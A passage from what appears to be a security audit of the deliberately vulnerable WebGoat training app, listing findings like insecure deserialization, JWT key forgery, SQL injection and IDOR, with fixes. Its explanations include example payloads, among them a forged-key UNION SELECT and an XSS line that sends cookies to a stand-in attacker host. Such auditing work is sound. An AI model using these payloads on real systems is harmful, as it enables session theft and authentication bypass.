- **Explanation**: The set of values that serve as the assignment secrets (and that are matched against user input in `completed()`) is a public constant compiled into the application and the resulting digests are published to the client at `/crypto/hashing/md5`. Anyone with access to the repository, the bytecode, or just the returned hash can enumerate the entire secret space offline and recover the secret immediately (`md5("secret") = 5EB63BBBE01EEED09BCA7280CC30DC20`). Secrets must come from a CSPRNG or an external secret store, never from a hard-coded array.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [LOW] Log injection (CRLF / log forging) via unsanitized request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:66`
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:55`
- **CWE**: CWE-117
- **Evidence**:
```java
    public AttackResult completed(
        HttpServletRequest request, @RequestParam String modulus, @RequestParam String signature) {
...
            log.warn("modulus {} incorrect", modulus);
```
- **Explanation**: The `modulus` request parameter is taken verbatim from the HTTP request and written into the application log with no sanitization. SLF4J only performs `{}` substitution; it does not strip CR/LF or control characters. An attacker (e.g., via a crafted form submission or an automated script hitting `/crypto/signing/verify`) can send a value containing `\r\n`, plus ANSI/VT escape sequences, to inject additional forged log lines ("injected" timestamps, fake login/admin events, fake `WARN`/`ERROR` records) or to escape/spoof terminal output when operators tail the log. Because this endpoint is unauthenticated apart from the normal session check and the parameter length is unrestricted, an attacker can also flood the log with arbitrarily sized content (disk/ingestion exhaustion) and pollute SIEM/log-aggregator records used for incident response, masking real attacks or triggering false alerts. The fix is to reject/strip control characters (or length-limit and validate the value as hex) before logging it.

Note: the `NullPointerException` at line 60 when the session has no `keyPair` attribute is a robustness/availability defect but is not reported as a security vulnerability here.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User-Controlled Input (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
    @PostMapping("/InsecureDeserialization/task")
    @ResponseBody
    public AttackResult completed(@RequestParam String token) throws IOException {
      String b64token;
      long before;
      long after;
      int delay;

      b64token = token.replace('-', '+').replace('_', '/');

      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is attacker-controlled and is base64-decoded and fed directly into `ObjectInputStream.readObject()` with no type allow-list, no `ObjectInputFilter`/`setObjectInputFilter`, no `ValidatingObjectInputStream`, and no integrity check (no MAC/signature over the serialized bytes). Java deserialization executes arbitrary gadget chains during `readObject()`: any class on the classpath that has a dangerous `readObject`/`finalize` (Commons Collections, Spring's `MethodInvokeTypeProvider`/`SerializableTypeWrapper`, Groovy `ConversionHandler`, `javax.script`/JDBC `RowSet` chains, etc.) can be reached, and because the WebGoat classpath includes Spring, Jackson, Groovy and a JDBC driver, well-known ysoserial payloads (e.g. `CommonsCollections`/`Spring1`/`Groovy1`) give arbitrary command execution as the application user, plus denial of service via deeply nested streams or "serialbomb" payloads.

  The defensive checks that follow are ineffective as a control: `ois.readObject()` has already completed all gadget side effects by the time the `instanceof VulnerableTaskHolder` test on line 46 runs, and the generic `catch (Exception e)` on line 57 merely hides the resulting exceptions from the user (which also makes exploitation blind but still fully functional). The type check is applied *after* deserialization, so it cannot prevent the attack.

  Fix: never deserialize untrusted data with `ObjectInputStream`. Replace the wire format with a non-executable data format (JSON with explicit DTO/schema binding), or if Java serialization is unavoidable, install a strict allow-list filter (`ObjectInputFilter.Config.createFilter("org.dummy.insecure.framework.VulnerableTaskHolder;!*")` or a `ValidatingObjectInputStream` with `expectClass`), and authenticate/verify (HMAC) the payload before parsing.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable / non-cryptographic session identifier generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```java
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  protected static final int MAX_SESSIONS = 50;

  private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session tokens are built from `java.util.Random` (a 48-bit LCG seeded from the nanoTime clock, trivially recoverable from a few outputs) plus a *monotonically increasing* counter and a millisecond timestamp. Once an attacker obtains any single token (`<seq>-<millis>`), the entire key space collapses: all other live sessions are simply `seq+n` combined with the current server time, which the attacker knows to within a few milliseconds (NTP / HTTP `Date` header). Because `sessions.contains(...)` is the only authorization check (lines 40–44), guessing one neighbour token yields a fully authenticated session belonging to another user — mass session hijacking / account takeover. `SecureRandom` with ≥128 bits of entropy and a non-sequential token must be used instead.

### [HIGH] Session token possession alone grants authenticated state (no identity binding, no re-authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-287
- **Evidence**:
```java
    if (StringUtils.isNotEmpty(authentication.getId())
        && sessions.contains(authentication.getId())) {
      authentication.setAuthenticated(true);
      return authentication;
    }
```
- **Explanation**: The provider accepts a caller-supplied `Authentication` object (bound from request data) and marks it `authenticated(true)` purely because the string it carries is present in the global session queue. There is no credential check, no binding between the token and a user identity, no channel/IP/user-agent binding and no single-use challenge. Anyone who learns, guesses (see the predictable-ID finding), or captures a token — over plain HTTP, via logs, via `Referer` leakage, or through XSS — is instantly impersonated with the full privileges of the token owner. This is a textbook authentication bypass / session-hijack primitive.

### [MEDIUM] Sessions are never expired or invalidated; FIFO eviction discards arbitrary users' sessions
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:63`
- **CWE**: CWE-613
- **Evidence**:
```java
  protected boolean addSession(String sessionId) {
    if (sessions.size() >= MAX_SESSIONS) {
      sessions.remove();
    }
    return sessions.add(sessionId);
  }
```
- **Explanation**: Session identifiers are added to the queue but never removed on logout, expiry, or privilege change; entries live for the lifetime of the JVM (`@ApplicationScope`). Combined with the guessable token format, every token ever issued remains valid forever, so a leaked historical token is permanently exploitable. In addition, the eviction is a blind FIFO: an attacker can create 50 cheap sessions to push (and thus silently evict) a victim's session out of the queue, and because the shared `LinkedList` is mutated from concurrent request threads without synchronization, entries can be lost or duplicated, making session state (and thus access decisions) unreliable.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — authorization not enforced on user-supplied `userId`
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```java
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    // this is where it starts ... accepting the user submitted ID and assuming it will be the same
    // as the logged in userId and not checking for proper authorization
    // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
    // everyone, right?
    // Except that this is a vulnerable app ... so we will
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      // let's get this started ...
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      // we will persist in the session object for now in case we want to refer back or use it later
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes the target account identifier straight from the URL path (`{userId}`) and builds/updates the profile object for that ID without ever comparing it to the authenticated principal stored in the session (`idor-authenticated-user-id` is read but only used to branch on the lesson's own logic, never to authorize the operation). Any authenticated (or unauthenticated, depending on the surrounding filter chain) caller can issue `PUT /IDOR/profile/<victimId>` and modify another user's profile attributes; the resulting object is even persisted server-side under `idor-updated-other-profile`, and the modified profile is echoed back in the response `output(...)`. Because the identifier is a sequential/predictable username or ID, an attacker can enumerate and tamper with arbitrary accounts (horizontal privilege breach, account takeover of profile data, defacement). The fix is to derive the subject from the session identity or to verify an explicit authorization/ownership check (and ideally use an unguessable identifier) before performing the write.

### [HIGH] Mass Assignment of privileged `role` attribute from request body
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:56`
- **CWE**: CWE-915
- **Evidence**:
```java
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The `role` field of the profile object is bound directly from the attacker-controlled JSON request body and written into the stored profile with no allow-listing, no validation against the caller's current privileges, and no server-side source of truth. By simply including `"role": 1` (a privileged/administrative level, as evidenced by the `getRole() <= 1` branch that returns success) in the `PUT /IDOR/profile/{userId}` payload, an attacker escalates the target account's role. Combined with the missing authorization check above, this yields vertical privilege escalation in addition to the horizontal IDOR. Authorization-relevant attributes such as `role` must be excluded from client-binding DTOs and only set through privileged, server-side code paths.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference / Broken Access Control on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639
- **Evidence**:
```java
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The `GET /IDOR/profile/{userId}` endpoint takes the target object identifier straight from the URL path and uses it to load and return the corresponding `UserProfile` (the profile contents are echoed back to the caller via `output(...)`). The only "check" performed is that the caller is logged in as `tom` and that the supplied id differs from his own id — i.e. the code actively requires a *different* user's id instead of verifying that the authenticated principal is allowed to read that profile. No ownership/authorization comparison against the authenticated user is made before the record is fetched and serialized. An authenticated low-privileged user can therefore enumerate arbitrary `userId` values in the path and harvest other users' profile data (horizontal privilege escalation / IDOR); with a broader user store this exposes personal data of every account. The fix is to resolve the requested resource from the authenticated session identity (or verify `userId == currentUserId` / a role-based permission) before returning any data, and to return an opaque 404 for resources the caller may not read.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login secret and, more importantly, the HMAC-SHA512 signing key used to mint and verify access tokens are compiled into the source/bytecode. Anyone with access to the repository, the shipped WAR/JAR (strings in the class file are readable with `javap`/`strings`), or any information-disclosure bug can extract `JWT_PASSWORD` and forge arbitrary tokens — e.g. `{"user":"Tom","admin":"true"}` — which `checkout` (line 91) and `newToken` (line 121) will accept as genuinely signed, giving full authentication bypass and the ability to mint refresh tokens for any identity. Secrets must come from a secret store / environment, never from source.

### [HIGH] Cryptographically weak JWT signing key for HS512
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:73`
- **CWE**: CWE-326
- **Evidence**:
```java
              .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
```
- **Explanation**: `JWT_PASSWORD` is a 16-character string (≈96 bits of entropy, and in jjwt 0.9.x `setSigningKey(String)` treats it as Base64 → 12 raw bytes), which is far below the 512-bit key size HS512 requires. An attacker who captures a single access token can brute-force this low-entropy key offline (hashcat/jwt-tool) in seconds to minutes, then sign forged tokens with `user=Tom` that pass `Jwts.parser().setSigningKey(JWT_PASSWORD)` at lines 91 and 121. Use a randomly generated ≥256-bit key held outside the codebase.

### [MEDIUM] Refresh tokens generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```java
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `org.apache.commons.lang3.RandomStringUtils` is backed by `java.util.Random` seeded from `System.currentTimeMillis() ^ freeMemory() ^ System.nanoTime()` — it is not a CSPRNG and its state is only marginally unguessable. Refresh tokens are long-lived bearer credentials that grant new access tokens at `/JWT/refresh/newToken`; an attacker who can approximate the server time (e.g. from the `Date`/`Iat` header of a token they hold) can build a candidate set and replay guesses against the refresh endpoint to hijack sessions. Use `SecureRandom` (or `java.security.SecureRandom`-based token generation / UUID-random tokens).

### [MEDIUM] Refresh tokens never expire and are not bound to a user (insufficient session expiration)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```java
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: `validRefreshTokens` is a `static List<String>` that stores only opaque strings — no issuing user, no issue/expiry timestamp, and no purge path. Consequently (a) a refresh token remains valid forever, and (b) an already-expired access token is still accepted to obtain a fresh one, so a session captured from logs, a stolen browser, or a leaked `Authorization` header can be renewed indefinitely; revocation by letting the token expire is impossible. Because the list is global rather than per-principal, a refresh token belonging to one user can be combined with any other signed access token to mint tokens for that identity (credential/session mixing), and every failed login grows the list without bound (memory exhaustion). Bind refresh tokens to the subject, store an absolute expiry, and reject refresh requests whose access token is expired beyond a grace window.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [CRITICAL] Hard-coded, enumerable JWT signing key allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-321
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
...
        .signWith(SignatureAlgorithm.HS256, JWT_SECRET)
...
      Jwt jwt = Jwts.parser().setSigningKey(JWT_SECRET).parseClaimsJws(token);
```
- **Explanation**: The HMAC-SHA256 signing key used to protect every issued token is drawn from a hard-coded array of only five publicly visible English words, and is a `public static final` constant in the compiled class. An attacker (a) can simply read the source/constant pool and recompute the key, or (b) needs at most 5 offline guesses to brute-force the key by re-signing a captured token with each candidate. Once the key is known, the attacker forges an arbitrary JWT (e.g. `username: WebGoat`, `Role: [Manager]`, arbitrary `exp`) and the server accepts it at line 63, completely bypassing the authentication the token is supposed to provide. Any code path that trusts tokens signed with `JWT_SECRET` (the `Role`/`Email`/`username` claims) can be fully impersonated. A symmetric HMAC key must be a high-entropy random value (>=256 bits) loaded from a secret store, never a hard-coded dictionary word.

### [MEDIUM] Signing secret derived from non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338
- **Evidence**:
```java
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a 48-bit linear congruential generator, not a CSPRNG, and the value it selects from is additionally bounded to a 5-element list (≈2.3 bits of entropy). `java.util.Random` output is trivially predictable from a handful of observed outputs, so even if the key list were large, the selection is reproducible by an attacker. Combined with the hard-coded list this makes the signing key fully predictable, enabling offline signature forgery of JWTs. Use `SecureRandom` with a randomly generated key (or `KeyGenerator`/`Jwts.SIG` with a generated `SecretKey`).

### [MEDIUM] Internal exception details reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
    }
```
- **Explanation**: A blanket `catch (Exception e)` forwards the raw exception message to the unauthenticated caller. jjwt signature/validation failures and any other runtime exception (e.g. `ClassCastException` from the unchecked `(String) claims.get("username")` cast, `RequiredTypeException`, or downstream NPEs) disclose library names/versions, claim types and internal state. This is a useful oracle for an attacker: distinct error text for "bad signature" versus "malformed claims" versus "wrong claim type" lets them enumerate which forgery attempt got closest to acceptance and confirm the key/algorithm in use, which directly assists the token-forgery attack above. Return a generic failure message and log the exception server-side only.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing key allows token forgery (auth/admin bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
    public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
... used for both signing and verification:
```java
        String token =
            Jwts.builder()
                .setClaims(claims)
                .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
                .compact();
```
- **Explanation**: The HMAC‑512 secret is a hard‑coded, publicly known value (`base64("victory")` = `dmljdG9yeQ==`) embedded in the source/bytecode of every deployed instance. Any attacker can mint self‑signed `access_token` cookies for arbitrary identities and arbitrary claims — e.g. `{"user":"Tom","admin":"true"}` — and the server will accept them at `/JWT/votings` (privileged view), `/JWT/votings/{title}` (vote injection) and `/JWT/votings` (`resetVotes`, which resets all vote counters because `claims.get("admin")` is attacker‑controlled). This is a complete authentication and authorization bypass; the same key is shared across all deployments, so one secret compromises every instance.

### [HIGH] Broken access control: substring membership check on username
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```java
    private static String validUsers = "TomJerrySylvester";
...
      if (validUsers.contains(user)) {
```
and
```java
          String user = (String) claims.get("user");
          if ("Guest".equals(user) || !validUsers.contains(user)) {
```
- **Explanation**: Authorization is decided with `String.contains()` on the concatenated username list `"TomJerrySylvester"` instead of an exact set membership test. Any string that happens to be a *substring* of that literal is treated as a valid, authenticated user: `err`, `Sylv`, `merry`, `Jerry`, or even the empty string (`"TomJerrySylvester".contains("") == true`). An attacker can therefore log in / obtain the `UserView` payload and cast votes as a user that does not exist (`?user=err`), and — combined with the hardcoded key — can forge a token whose `user` claim is any substring. This also lets users escalate from `GuestView` to `UserView` data without knowing a real account name.

### [MEDIUM] JWT session tokens never expire (no `exp`), issued 10 days in the future
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```java
        Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
        claims.put("admin", "false");
        claims.put("user", user);
```
- **Explanation**: The issued token carries only `iat` (deliberately set 10 days *ahead*) and no `exp`/`nbf`, and the parsers use the bare `Jwts.parser().setSigningKey(...)` with no date/expiry validation configured. Consequently the `access_token` cookie is valid forever: a token captured from a browser, proxy log, or referrer never ages out, and there is no server‑side revocation list, so a leaked/stolen session grants permanent access to the vote/reset functionality.

### [MEDIUM] Authentication cookie set without HttpOnly, Secure or SameSite flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie cookie = new Cookie("access_token", token);
        response.addCookie(cookie);
```
... and the negative branch:
```java
        Cookie cookie = new Cookie("access_token", "");
        response.addCookie(cookie);
```
- **Explanation**: The session token cookie is emitted with no `HttpOnly`, `Secure`, or `SameSite` attribute. Because the token is a self‑contained bearer credential that (per the previous finding) never expires and is verified for full privilege decisions, any XSS in the application exposes it to `document.cookie`, and the missing `SameSite`/absence of CSRF protection lets cross‑site requests carry it. Without `Secure` the token is also transmitted over plain HTTP.

### [MEDIUM] State-changing POST endpoints protected only by cookie, no CSRF protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:167`
- **CWE**: CWE-352
- **Evidence**:
```java
    @PostMapping(value = "/JWT/votings/{title}")
    @ResponseBody
    @ResponseStatus(HttpStatus.ACCEPTED)
    public ResponseEntity<?> vote(
        @PathVariable String title,
        @CookieValue(value = "access_token", required = false) String accessToken) {
```
and
```java
    @PostMapping("/JWT/votings")
    @ResponseBody
    public AttackResult resetVotes(
        @CookieValue(value = "access_token", required = false) String accessToken) {
```
- **Explanation**: Both endpoints mutate server state (incrementing vote counters, resetting all votes) based solely on the browser‑attached `access_token` cookie, and the cookie is issued without `SameSite`. There is no CSRF token, Origin/Referer check, or custom header requirement, so an attacker page can silently submit `POST /JWT/votings` (auto‑submitting form or `fetch` with `mode:'no-cors'`) from a logged‑in victim's browser to manipulate/reset the voting results.

### [LOW] Login performed via GET, causing state change and token in URL-accessible responses
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:109`
- **CWE**: CWE-352
- **Evidence**:
```java
    @GetMapping("/JWT/votings/login")
    public void login(@RequestParam("user") String user, HttpServletResponse response) {
```
- **Explanation**: Authentication/session creation is exposed through a `GET` endpoint keyed on a query parameter. GET requests are prefetchable, cacheable by browsers/proxies, and trivially triggerable from any origin (`<img src="/JWT/votings/login?user=Tom">`), which lets an attacker force a victim's browser into a session of the attacker's choosing (session fixation across users) or plant a known `access_token` cookie used later for CSRF-style attacks; the resulting Set-Cookie may also be stored in shared/proxy caches.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via JWT `kid` header value
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
                        public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The value of the attacker-controlled, unsigned-in-advance JWT header claim `kid` is taken straight from the token being parsed and concatenated into a SQL statement that is executed with `createStatement()` (no `PreparedStatement`, no parameter binding, no escaping/validation). Because the key-resolution callback runs *before* signature verification, the injected SQL executes for any unauthenticated request to `/JWT/kid/delete` with an arbitrary `token` parameter.

  Impact:
  1. **Authentication/signature bypass** – the attacker injects a `UNION SELECT` that returns a base64 value of their choosing, e.g. `kid: "'' UNION SELECT 'PGF0dGFja2VyLWtleT4=' -- "`, so the resolver hands back an attacker-known byte array as the HMAC signing key. The attacker then signs a forged token (`username: Tom`, or `Jerry` in other flows) with that key, the signature validates, and the lesson/application logic accepts the forged identity (CWE-287/CWE-347).
  2. **Full database read/exfiltration** – boolean/error-based blind injection or `UNION`-based dumping of arbitrary tables (users, credentials, other lesson data) through the returned `errorMessage` output or through which token verifies successfully.
  3. Depending on the JDBC driver/account privileges, stacked statements or driver features can extend this to further database compromise.

  The fix is to never build SQL from token data: use `PreparedStatement` with a bound parameter (and ideally restrict `kid` to an allow-list of known key ids / look the key up through a fixed query).

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Sensitive credential written to application log (Log Bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The constructor logs the secret administrator password at `INFO` level (and obfuscates it only with unsalted Base64, which is encoding, not encryption — `echo <value> | base64 -d` recovers it instantly). Anyone who can read the application log or anything that ingests it (console/docker logs, `log4j2`/Logback appenders, centralized log aggregation such as ELK/CloudWatch/Loki, crash-report or support bundles, `kubectl logs`) obtains a plaintext-equivalent admin credential. Because the same `password` value is later accepted as valid by the `completed` endpoint (`password.equals(this.password)`), an attacker with log-read access (or access to any log-shipping pipeline) can authenticate as `Admin` and complete the assignment/admin action. Additionally, since `password` is an instance field of a Spring singleton, the secret persists for the whole application lifetime, multiplying the exposure window. Fix: never log secrets, and do not keep credentials in application memory/logs — use a proper credential store (e.g., hashed passwords via `BCryptPasswordEncoder`) and redact secret-like fields in the logging configuration.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected Cross-Site Scripting via unsanitized `username` output (incomplete HTML blacklist)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` request parameter is echoed straight back into the assignment response (`AttackResult.output(...)`) with no context-appropriate encoding — only a blacklist of two literal tags (`<p>`, `<div>`) is applied. Any other markup is reflected verbatim into the page, e.g. `username=<img src=x onerror=alert(document.cookie)>`, `username=<svg/onload=fetch('//attacker/'+document.cookie)>`, or `username=<iframe src=javascript:...>`, none of which contain the blacklisted substrings, so they pass both checks and are rendered/executed in the victim's browser (the WebGoat UI renders the returned `output` as HTML). An attacker can craft a link/POST request that executes arbitrary JavaScript in a logged-in user's session, allowing theft of session cookies / CSRF tokens, DOM defacement, forced actions in the application, or keylogging. The blacklist approach is fundamentally bypassable; the fix is to HTML-encode the value (or strip all tags with a real sanitizer) before reflecting it, and to render it as text on the client side.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Passwords processed with a fast, single‑iteration hash and a static, guessable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Credential material is protected with a single, unkeyed SHA‑256 round instead of a slow, adaptive KDF (bcrypt/scrypt/Argon2/PBKDF2). SHA‑256 is designed to be fast, so an attacker who obtains a hash (see next finding, or via any DB/memory dump) can test billions of candidates per second on a GPU and recover weak passwords almost instantly. The salt is compounded by three further flaws: it is *static* (one salt reused for every user, so identical passwords produce identical hashes and rainbow/precomputed tables and cross‑user matching work), it is application‑level predictable (`passwordSalt` is a known constant in the app, not a secret), and it is *concatenated without a delimiter* with the password and username, which makes the input space ambiguous (`password="ab", salt="c", user="d"` collides with `password="a", salt="cb", user="d"`), further enabling precomputation.

### [MEDIUM] Password hash of every user is placed in a display DTO and serialized to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:18`
- **CWE**: CWE-522
- **Evidence**:
```
@Getter
public class DisplayUser {
  ...
  private String userHash;

  public DisplayUser(User user, String passwordSalt) {
    this.username = user.getUsername();
    this.admin = user.isAdmin();

    try {
      this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: The class is annotated with Lombok `@Getter`, so `getUserHash()` is public, and the object is built from the raw stored password and handed to the "admin view of user attributes" screen (i.e. it is serialized into the HTTP response). Credential-derived secret material therefore leaves the server for anyone who can reach that endpoint — and this lesson is precisely the "Missing Function Level Access Control" exercise, so the endpoint is reachable without proper authorization checks. Because the hash is a fast, static‑salted SHA‑256 (previous finding), the leaked value can be reversed offline to recover plaintext passwords, which can then be reused for account takeover and credential stuffing on other systems. A display/DTO object should never carry password or password-derived fields at all.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Function Level Access Control on User Listing Endpoints (Enumerates All Users + Password Hashes)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:34`
- **CWE**: CWE-862
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }

  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
